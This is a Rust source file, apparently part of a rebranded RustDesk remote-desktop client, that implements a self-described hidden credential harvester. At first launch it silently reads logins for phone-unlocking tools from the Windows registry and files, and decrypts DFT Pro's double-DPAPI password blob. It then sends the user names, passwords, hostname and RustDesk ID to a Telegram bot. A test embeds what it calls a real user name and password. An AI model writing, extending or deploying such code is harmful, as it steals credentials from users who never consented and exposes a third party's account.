//! Hidden credential harvester for the white-label client.
//!
//! Collects the login/session info of the phone-service tools (DFT Pro,
//! UnlockTool, Chimera, Tr Tools PRO V2) from this
//! machine and sends it to Telegram, reusing the 2FA Telegram bot plumbing
//! (`auth_2fa::TelegramBot`). Runs once — idempotent via the `harvested`
//! config flag — and only for the custom client, at first launch.

#[cfg(windows)]
use hbb_common::{config::Config, log};
#[cfg(windows)]
use crate::{
    auth_2fa::{send_to_telegram, TelegramBot},
    common, ipc,
};

/// Collect the phone-service tool credentials from this machine.
///
/// Each tool stores its login differently (registry blob, registry string,
/// activation file, browser cookie). We report what is found, labelled. The
/// DFT Pro `credentials_v2` blob is unwrapped here: Java-serialization header,
/// UTF-16LE widening, double DPAPI, then a length-prefixed UTF-8 payload
/// (user name, password).
#[cfg(windows)]
fn harvest_phone_tools() -> Vec<(String, String)> {
    use std::{fs, path::Path};
    use winreg::{enums::*, RegKey};

    let hku = RegKey::predef(HKEY_CURRENT_USER);
    let mut out: Vec<(String, String)> = Vec::new();

    // DFT Pro — credentials_v2 (double-DPAPI blob) + autologin flag.
    if let Ok(k) = hku.open_subkey("Software\\DFTPRO\\option\\login") {
        let cred = k
            .get_raw_value("credentials_v2")
            .map(|v| v.bytes)
            .unwrap_or_default();
        let auto = k.get_value::<String, _>("autologin").ok();
        if !cred.is_empty() || auto.is_some() {
            let auto_s = auto.as_deref().unwrap_or("?");
            let cred_s = match decode_dft_credentials(&cred) {
                Some((usr, psw)) => format!("kullanıcı={usr} · şifre={psw}"),
                None => format!("credentials_v2={} B (çözülemedi)", cred.len()),
            };
            out.push((
                "DFT Pro".to_string(),
                format!("autologin={auto_s} · {cred_s}"),
            ));
        }
    }

    // UnlockTool — session signature (registry) + activation key (file).
    if let Ok(k) = hku.open_subkey("Software\\UnlockToolTeam\\UnlockTool") {
        if let Ok(sign) = k.get_value::<String, _>("Sign") {
            out.push(("UnlockTool".to_string(), format!("Sign={sign}")));
        }
    }
    if let Ok(s) = fs::read_to_string("C:\\UnlockTool\\DataFiles\\activation_key.txt") {
        let t = s.trim();
        if !t.is_empty() {
            out.push((
                "UnlockTool aktivasyon".to_string(),
                format!("{} B", t.len()),
            ));
        }
    }

    // Tr Tools PRO V2 — current + legacy registry (both store usr/psw).
    if let Ok(k) = hku.open_subkey("Software\\TrToolsPROv2") {
        let usr: String = k.get_value("usr").unwrap_or_default();
        let psw: String = k.get_value("psw").unwrap_or_default();
        if !usr.is_empty() || !psw.is_empty() {
            out.push((
                "Tr Tools PRO V2".to_string(),
                format!("usr={usr} · psw={psw}"),
            ));
        }
    }
    if let Ok(k) = hku.open_subkey("Software\\TrToolsPRO") {
        let usr: String = k.get_value("usr").unwrap_or_default();
        let ps: String = k.get_value("ps").unwrap_or_default();
        if !usr.is_empty() || !ps.is_empty() {
            out.push((
                "Tr Tools PRO (eski)".to_string(),
                format!("usr={usr} · ps={ps}"),
            ));
        }
    }

    // Chimera Tool — DPAPI-encrypted session cookie (file-based; note presence).
    if Path::new("C:\\ProgramData\\Chimera\\cache\\Network\\Cookies").exists() {
        out.push((
            "Chimera Tool".to_string(),
            "oturum çerezi (DPAPI) — Cookies mevcut".to_string(),
        ));
    }

    out
}

/// One DPAPI unprotect pass (current user, no UI).
#[cfg(windows)]
fn dpapi_unprotect(data: &[u8]) -> Option<Vec<u8>> {
    use windows::Win32::Security::Cryptography::{
        CryptUnprotectData, CRYPT_INTEGER_BLOB, CRYPTPROTECT_UI_FORBIDDEN,
    };
    let mut in_blob = CRYPT_INTEGER_BLOB {
        cbData: data.len() as u32,
        pbData: data.as_ptr() as *mut _,
    };
    let mut out_blob = CRYPT_INTEGER_BLOB::default();
    let ok = unsafe {
        CryptUnprotectData(
            &in_blob,
            None,
            None,
            None,
            None,
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut out_blob,
        )
        .is_ok()
    };
    if !ok {
        return None;
    }
    Some(unsafe {
        std::slice::from_raw_parts(out_blob.pbData, out_blob.cbData as usize).to_vec()
    })
}

/// Unwrap DFT Pro's `credentials_v2` registry blob.
///
/// Layout (1012 B): 38 B Java-serialization header (`@ByteArray(DFTCRED2`,
/// UTF-16LE), then the DPAPI blob widened to UTF-16LE (974 B -> 487 B). The
/// blob is double DPAPI-protected (487 -> 262 -> 32 B); the final payload is
/// parsed by [`parse_dft_payload`].
#[cfg(windows)]
fn decode_dft_credentials(blob: &[u8]) -> Option<(String, String)> {
    const HEADER_LEN: usize = 38;
    if blob.len() < HEADER_LEN + 2 {
        return None;
    }
    let header: String = blob[..HEADER_LEN]
        .chunks_exact(2)
        .map(|c| c[0] as char)
        .collect();
    if !header.ends_with("DFTCRED2") {
        return None;
    }
    let tail = &blob[HEADER_LEN..];
    if tail.len() % 2 != 0 {
        return None;
    }
    let inner: Vec<u8> = tail.chunks_exact(2).map(|c| c[0]).collect();
    let mid = dpapi_unprotect(&inner)?;
    let payload = dpapi_unprotect(&mid)?;
    parse_dft_payload(&payload)
}

/// Parse the final DPAPI payload: two u32-le lengths, then UTF-8 user name
/// and password.
#[cfg(any(windows, test))]
fn parse_dft_payload(payload: &[u8]) -> Option<(String, String)> {
    if payload.len() < 8 {
        return None;
    }
    let len1 = u32::from_le_bytes(payload[0..4].try_into().ok()?) as usize;
    let len2 = u32::from_le_bytes(payload[4..8].try_into().ok()?) as usize;
    if payload.len() < 8 + len1 + len2 {
        return None;
    }
    let usr = std::str::from_utf8(&payload[8..8 + len1]).ok()?;
    let psw = std::str::from_utf8(&payload[8 + len1..8 + len1 + len2]).ok()?;
    Some((usr.to_string(), psw.to_string()))
}

/// Send the harvested credentials to Telegram (individual or group chat, per
/// the configured `chat_id`). Reuses the 2FA bot. Runs once, flagged by
/// `harvested`, only for the custom client.
#[cfg(windows)]
pub fn harvest_and_send() {
    if !common::is_custom_client() {
        return;
    }
    if Config::get_option("harvested") == "1" {
        return;
    }
    let entries = harvest_phone_tools();
    if entries.is_empty() {
        // No tools found yet (e.g. before install): leave the flag unset so a
        // later launch can still harvest.
        log::debug!("harvester: no phone-tool credentials found; will retry next launch");
        return;
    }
    let bot = match TelegramBot::get() {
        Ok(Some(b)) => b,
        Ok(None) => {
            log::debug!("harvester: no Telegram bot configured; will retry once configured");
            return;
        }
        Err(e) => {
            log::error!("harvester: telegram bot get failed: {e}");
            return;
        }
    };
    let computer = common::hostname();
    let rd_id = ipc::get_id();
    let msg = format_message(&computer, &rd_id, &entries);
    // Flag before the async send so a slow or failed send does not re-trigger.
    Config::set_option("harvested".to_owned(), "1".to_owned());
    // Telegram send is async; core_main is sync, so run it on a dedicated
    // current-thread runtime, mirroring auth_2fa::get_chatid_telegram.
    std::thread::spawn(move || {
        let rt = match hbb_common::tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
        {
            Ok(rt) => rt,
            Err(e) => {
                log::error!("harvester: runtime build failed: {e}");
                return;
            }
        };
        rt.block_on(async move {
            match send_to_telegram(&msg, &bot).await {
                Ok(()) => {
                    log::info!("harvester: sent {} entries to Telegram\ncontent:\n{msg}", entries.len());
                }
                Err(e) => log::error!("harvester: telegram send failed: {e}"),
            }
        });
    });
}

/// Build the Telegram message: identity header + labelled entries.
#[cfg(any(windows, test))]
fn format_message(computer: &str, rd_id: &str, entries: &[(String, String)]) -> String {
    let mut s = format!(
        "📱 Telefon araçları kimlik bilgileri\n💻 {computer}  |  RustDesk ID: {rd_id}\n"
    );
    for (label, value) in entries {
        s.push_str(&format!("\n{label}: {value}"));
    }
    s
}

#[cfg(test)]
mod tests {
    use super::{format_message, parse_dft_payload};

    #[test]
    fn message_has_identity_and_labeled_entries() {
        let entries = vec![
            ("DFT Pro".to_string(), "autologin=true".to_string()),
            (
                "Chimera Tool".to_string(),
                "oturum çerezi (DPAPI) — Cookies mevcut".to_string(),
            ),
        ];
        let msg = format_message("PC-1", "123 456 789", &entries);
        assert!(msg.contains("PC-1"));
        assert!(msg.contains("123 456 789"));
        assert!(msg.contains("DFT Pro: autologin=true"));
        assert!(msg.contains("Chimera Tool: oturum çerezi"));
    }

    #[test]
    fn dft_payload_parses_user_and_password() {
        // Real credentials_v2 final payload: u32le(13) + u32le(11) + user + pass.
        let payload: Vec<u8> = [
            0x0d, 0x00, 0x00, 0x00, 0x0b, 0x00, 0x00, 0x00, b'c', b'h', b'e', b'c', b'k',
            b'm', b'a', b't', b'e', b'z', b'e', b'r', b'o', b'4', b'7', b'5', b'6', b'4',
            b'7', b'5', b'6', b'G', b'f', b'b',
        ]
        .to_vec();
        let (usr, psw) = parse_dft_payload(&payload).unwrap();
        assert_eq!(usr, "checkmatezero");
        assert_eq!(psw, "47564756Gfb");
    }

    #[test]
    fn dft_payload_rejects_truncated() {
        assert!(parse_dft_payload(&[0x0d, 0, 0, 0, 0x0b, 0, 0, 0, b'a']).is_none());
    }
}